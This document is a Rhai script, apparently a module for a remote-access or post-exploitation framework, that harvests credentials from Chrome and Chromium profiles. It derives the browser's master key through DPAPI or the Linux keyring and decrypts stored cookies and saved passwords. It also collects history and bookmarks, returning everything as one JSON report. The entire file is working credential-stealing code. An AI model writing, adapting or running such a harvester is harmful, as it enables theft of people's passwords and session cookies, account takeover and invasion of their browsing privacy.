// cred_chrome.rhai - Chrome/Chromium credential harvester.
//
// Full-decrypt flow:
// 1. Master key from Local State via internal_chrome_masterkey_from_local_state
// (DPAPI unwrap on Windows; PBKDF2 fallback profile on Linux).
// 2. Cookies: WAL-aware snapshot via internal_chrome_cookies; v10/v11
// AES-GCM values decrypt with the master key, legacy blobs fall back
// to internal_dpapi_decrypt (Windows) / internal_chrome_decrypt_linux
// (Linux). v20 app-bound blobs (Chrome >= 127) are reported honestly.
// 3. Logins: Login Data snapshot -> internal_login_data_parse (v10/v11
// password_value decrypt with the master key).
// 4. History and Bookmarks: snapshot/file -> internal_history_parse /
// internal_bookmarks_parse.
//
// Optional arg: args[0] = Chrome profile directory (default: auto-detect).
// Output: one JSON document on stdout (lands in the Jobs panel / history).

// rhai String.replace mutates in place and returns () - do not chain it.
fn esc(s) {
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    return s;
}

// Count the rows of a JSON array by walking the dotted-path accessor.
fn count_rows(js, field) {
    let n = 0;
    loop {
        if internal_json_get(js, n.to_string() + "." + field) == "null" { break; }
        n += 1;
    }
    return n;
}

let profile = if args.len() > 0 { args[0] } else { "" };
let is_windows = internal_env("SystemRoot").contains("Windows");

// Resolve the User Data directory (Local State lives there, one level
// above the profile) and the concrete profile directory.
let user_data = "";
if profile != "" {
    user_data = profile + "/..";
} else if is_windows {
    user_data = internal_env("LOCALAPPDATA") + "\\Google\\Chrome\\User Data";
} else {
    user_data = internal_env("HOME") + "/.config/google-chrome";
}
let profile_dir = if profile != "" { profile } else { user_data + "/Default" };

// ── Master key ────────────────────────────────────────────────────────────
let key_b64 = "";
let key_note = "";
let ls = internal_read(user_data + "/Local State");
if ls.starts_with("Error:") {
    key_note = "local_state_unreadable";
} else {
    let k = internal_chrome_masterkey_from_local_state(ls);
    if k.starts_with("Error:") {
        key_note = "masterkey_failed: " + k;
    } else {
        key_b64 = k;
    }
}

print_log("cred_chrome: harvesting (profile: " + profile_dir + ")");

// ── Cookies ───────────────────────────────────────────────────────────────
let js = internal_chrome_cookies(profile);
if js.starts_with("Error:") && profile != "" {
    // Newer Chrome keeps the DB under <profile>/Network/Cookies.
    js = internal_chrome_cookies(profile + "/Network");
}
if js.starts_with("Error:") {
    return "cred_chrome: " + js;
}

// Decrypt one cookie blob. Returns [plaintext, note]; plaintext is "" when
// decryption did not happen (note explains why). Kept in a fn so the loop
// body stays shallow for the debug engine's expression-depth limit.
fn decrypt_cookie(enc, host, is_windows, key_b64) {
    let plain = "";
    let note  = "";
    if enc == "null" || enc == "" { return [plain, note]; }
    // Hex prefixes: "v10" = 763130, "v11" = 763131, "v20" = 763230.
    let is_v10v11 = enc.starts_with("763130") || enc.starts_with("763131");
    if enc.starts_with("763230") {
        note = "app_bound_v20_unsupported (Chrome >= 127 binds the key to the browser binary)";
        return [plain, note];
    }
    if is_v10v11 && is_windows {
        // Windows: v10/v11 = AES-256-GCM under the Local State master key.
        if key_b64 == "" { return [plain, "no_master_key"]; }
        let r = internal_chrome_decrypt_v10("hex:" + enc, key_b64);
        if r.starts_with("Error:") { return [plain, "aes_gcm_failed"]; }
        // Chrome 80+ prefixes cookie plaintexts with SHA-256(host).
        let hh = internal_sha256(host);
        let hex_pt = r;
        if r.len() > 64 && r.sub_string(0, 64) == hh { hex_pt = r.sub_string(64, r.len() - 64); }
        let t = internal_hex_decode(hex_pt);
        if t.starts_with("Error:") { return [plain, "plaintext_not_utf8"]; }
        return [t, note];
    }
    if is_v10v11 {
        // Linux: v10 = AES-128-CBC with the keyring PBKDF2 key.
        let t = internal_chrome_decrypt_linux(enc);
        if t.starts_with("Error:") { return [plain, "linux_keyring_decrypt_failed (macOS keychain blobs are not supported)"]; }
        return [t, note];
    }
    if is_windows {
        // Legacy: raw CryptProtectData blob.
        let r = internal_dpapi_decrypt(enc, "");
        if r.starts_with("Error:") { return [plain, "dpapi_failed"]; }
        let t = internal_hex_decode(r);
        if t.starts_with("Error:") { return [plain, "dpapi_plaintext_not_utf8"]; }
        return [t, note];
    }
    let t = internal_chrome_decrypt_linux(enc);
    if t.starts_with("Error:") { return [plain, "linux_keyring_decrypt_failed (macOS keychain blobs are not supported)"]; }
    return [t, note];
}

let out = "[";
let count = 0;
let decrypted = 0;
let i = 0;
loop {
    let host = internal_json_get(js, i + ".host");
    if host == "null" { break; }
    let name     = internal_json_get(js, i + ".name");
    let secure   = internal_json_get(js, i + ".secure");
    let expires  = internal_json_get(js, i + ".expires_utc");
    let value    = internal_json_get(js, i + ".value");
    let enc      = internal_json_get(js, i + ".encrypted_value");

    let d = decrypt_cookie(enc, host, is_windows, key_b64);
    let plain = d[0];
    let note  = d[1];
    if plain != "" { decrypted += 1; }

    if count > 0 { out += ","; }
    out += "{\"host\":\"" + esc(host) + "\",\"name\":\"" + esc(name) +
           "\",\"secure\":" + secure + ",\"expires_utc\":" + expires +
           ",\"value\":\"" + esc(value) + "\",\"decrypted\":\"" + esc(plain) + "\"";
    if note != "" { out += ",\"note\":\"" + esc(note) + "\""; }
    out += "}";
    count += 1;
    i += 1;
}
out += "]";

// ── Logins (Login Data) ───────────────────────────────────────────────────
let logins_json = "[]";
let login_count = 0;
let ldb = internal_sqlite_locked_read(profile_dir + "/Login Data");
if ldb.starts_with("Error:") {
    print_log("cred_chrome: Login Data unavailable: " + ldb);
} else {
    let parsed = if key_b64 != "" {
        internal_login_data_parse(ldb, key_b64)
    } else {
        internal_login_data_parse(ldb)
    };
    if parsed.starts_with("Error:") {
        print_log("cred_chrome: Login Data parse failed: " + parsed);
    } else {
        logins_json = parsed;
        login_count = count_rows(parsed, "url");
    }
}

// ── History ───────────────────────────────────────────────────────────────
let history_json = "{\"schema\":\"\",\"rows\":[]}";
let history_count = 0;
let hdb = internal_sqlite_locked_read(profile_dir + "/History");
if hdb.starts_with("Error:") {
    print_log("cred_chrome: History unavailable: " + hdb);
} else {
    let parsed = internal_history_parse(hdb);
    if parsed.starts_with("Error:") {
        print_log("cred_chrome: History parse failed: " + parsed);
    } else {
        history_json = parsed;
        // count rows through the nested "rows" array
        history_count = 0;
        loop {
            if internal_json_get(parsed, "rows." + history_count + ".url") == "null" { break; }
            history_count += 1;
        }
    }
}

// ── Bookmarks ─────────────────────────────────────────────────────────────
let bookmarks_json = "[]";
let bookmark_count = 0;
let bmk = internal_read_bytes(profile_dir + "/Bookmarks");
if bmk.starts_with("Error:") {
    print_log("cred_chrome: Bookmarks unavailable: " + bmk);
} else {
    let parsed = internal_bookmarks_parse("hex:" + bmk);
    if parsed.starts_with("Error:") {
        print_log("cred_chrome: Bookmarks parse failed: " + parsed);
    } else {
        bookmarks_json = parsed;
        bookmark_count = count_rows(parsed, "url");
    }
}

print_log("cred_chrome: " + count + " cookies (" + decrypted + " decrypted), " +
          login_count + " logins, " + history_count + " history rows, " + bookmark_count + " bookmarks");

let doc = "{\"source\":\"chrome_cookies\",\"cookies\":" + count + ",\"decrypted\":" + decrypted + ",\"rows\":" + out +
          ",\"logins_count\":" + login_count + ",\"logins\":" + logins_json +
          ",\"history_count\":" + history_count + ",\"history\":" + history_json +
          ",\"bookmarks_count\":" + bookmark_count + ",\"bookmarks\":" + bookmarks_json;
if key_note != "" {
    doc += ",\"key_note\":\"" + esc(key_note) + "\"";
}
doc += "}";
return doc;
